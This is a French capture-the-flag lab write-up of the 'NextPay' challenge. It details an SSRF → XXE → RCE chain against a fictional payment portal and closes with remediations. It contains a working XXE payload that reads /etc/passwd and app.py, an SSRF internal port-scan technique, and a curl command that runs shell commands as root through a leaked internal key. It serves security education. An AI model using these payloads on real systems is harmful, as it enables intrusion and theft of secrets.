# 📝 Write-up — NextPay (chaîne Enum → SSRF → XXE → RCE)

|                |                                                              |
| -------------- | ------------------------------------------------------------ |
| **Plateforme** | ZeroDay Academy — « NextPay » (devoir : rapport de pentest)  |
| **Cible**      | Passerelle de paiement fintech fictive, portail marchand     |
| **Catégorie**  | Web — SSRF / XXE / RCE (chaîne complète)                     |
| **Approche**   | Black box (aucun compte au départ, aucun code, aucun indice) |
| **Dates**      | 14-16 déc. 2026                                              |
| **Flag**       | `FLAG{enum_xxe_file_read_ssrf_internal_rce_full_chain}`      |

> ⚠️ Instances éphémères (1 h) : l'host, le cookie de session et le port du Flask interne changent à chaque redéploiement. Dans les commandes : `<INSTANCE>` = host courant, `<SESSION>` = cookie de session, `<PORT>` = port Flask interne (variable).

## 1. Énoncé

Compromettre une passerelle de paiement fintech (portail marchand) en black box : aucun compte au départ, aucun code, aucun indice. Objectif = accès système + flag.

## 2. Recon & analyse (accès initial)

- Portail marchand, page de login. Identifiants fournis : `merchant/merchant2024` et `support/support2024`.
- Après login → `/dashboard`, qui contient un **Webhook Tester** (champ URL) → `POST /api/v2/webhook/test`.
- `sqlmap` sur le webhook : rien (pas d'injection SQL).

## 3. Résolution (kill-chain)

### Étape 1 — SSRF (Webhook Tester, readable)

Le webhook tester fait **le serveur** requêter l'URL fournie (confirmé : requête reçue sur webhook.site avec l'IP du lab, pas la mienne) et **renvoie toute la réponse** (body/headers/status) dans la page → **SSRF readable**.

→ Pivot vers le loopback (`127.0.0.1`), injoignable de l'extérieur. Scan de ports interne via l'oracle d'erreur :

- port fermé → `[Errno 111] Connection refused`
- port ouvert → vraie réponse HTTP

→ Flask interne trouvé (header `Server: Werkzeug`), port variable selon l'instance.

### Étape 2 — Énumération interne

`GET http://127.0.0.1:<PORT>/api/v2/docs` (via SSRF) → liste les endpoints, dont le crucial :

- `POST /api/v2/transactions/import` — « Import transactions from XML feed » (format ISO 20022 subset)

### Étape 3 — XXE (import XML → lecture de fichiers arbitraires, en root)

L'endpoint d'import parse du XML sans désactiver les entités externes et **reflète les champs** dans la réponse → **XXE readable**. Canal de lecture via le champ `description`.

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<transactions><transaction><id>1</id><amount>1</amount><currency>EUR</currency><description>&xxe;</description></transaction></transactions>
```

- `file:///proc/self/status` → `Uid: 0 0 0 0` → **process en root**.
- **Astuce** : `file:///proc/self/cwd/app.py` → lit le source **sans connaître le chemin absolu** (`/proc/self/cwd` = dossier de travail du process).

Fuites majeures dans `app.py` :

- `INTERNAL_API_KEY = 'npk_internal_...'` (clé interne)
- `/app/config.yaml` : creds DB/redis, secret Stripe, note « Admin ops available at `/internal/admin` »
- namespace `/internal/` (interdit dans `robots.txt`)

### Étape 4 — RCE (Internal Admin Diagnostics)

`/internal/` exige le header `X-Internal-Key` (fuité via la XXE). Endpoint joignable **directement en façade** (la SSRF a servi à le découvrir ; l'exploitation ne nécessite que la clé).

- `GET /internal/admin` (+ header) → `/internal/admin/diagnostics` (POST, « Run system diagnostics command »)
- `POST /internal/admin/diagnostics` avec `{"cmd":"..."}` → **exécution shell directe**

```bash
curl -s -X POST https://<INSTANCE>/internal/admin/diagnostics \
  -H "X-Internal-Key: <INTERNAL_API_KEY>" \
  -H "Cookie: session=<SESSION>" \
  -H "Content-Type: application/json" \
  --data '{"cmd":"id"}'
# → uid=0(root) gid=0(root) groups=0(root)
```

Flag : `{"cmd":"cat /flag.txt"}` → `FLAG{enum_xxe_file_read_ssrf_internal_rce_full_chain}`

## 4. Exploit & preuves

**Chaîne complète :** Recon → **SSRF** (webhook) → **énum interne** (`/api/v2/docs`) → **XXE** (file read root → source + clé interne) → **RCE** (`/internal/admin/diagnostics`).

Pièges XXE rencontrés :

- `&xxe` sans `;` → `EntityRef: expecting ';'`.
- Fichiers à octets nuls (`/proc/self/cmdline`, `/proc/self/environ`) → `Char 0x0 out of allowed range` → illisibles.
- Fichiers contenant `<` / `&` → re-parsés comme du XML → sortie cassée/tronquée.
- Débogueur Werkzeug (`?__debugger__=yes&cmd=resource&f=debugger.js`) → OFF, piste écartée (les `&` doivent arriver bruts à la cible, via body JSON).

## 5. Leçon à retenir / remédiations

Vulns à ficher (avec CVSS) : **SSRF** (webhook), **XXE** (import XML), **Broken Access Control / secrets en dur**, **Command Execution / RCE** (diagnostics).

Remédiations clés :

- **Webhook tester** : allowlist de domaines, interdire loopback / IP privées / metadata, ne pas renvoyer la réponse brute.
- **Parseur XML** : désactiver DTD et entités externes (`resolve_entities=False`, `no_network=True`, ou `defusedxml`).
- **Secrets** : rien en dur ; config hors webroot et non lisible par l'app.
- **`/internal`** : non exposé en façade + vraie authn/authz (pas une simple clé statique).
- **Diagnostics** : supprimer l'exécution shell, ou allowlist stricte sans interpréteur.

> ⚠️ Côté **rapport client** : ne jamais coller le flag ni les secrets en clair → on montre l'accès (`id` = root), pas la donnée. (Ici c'est un write-up de lab, donc le flag figure.)
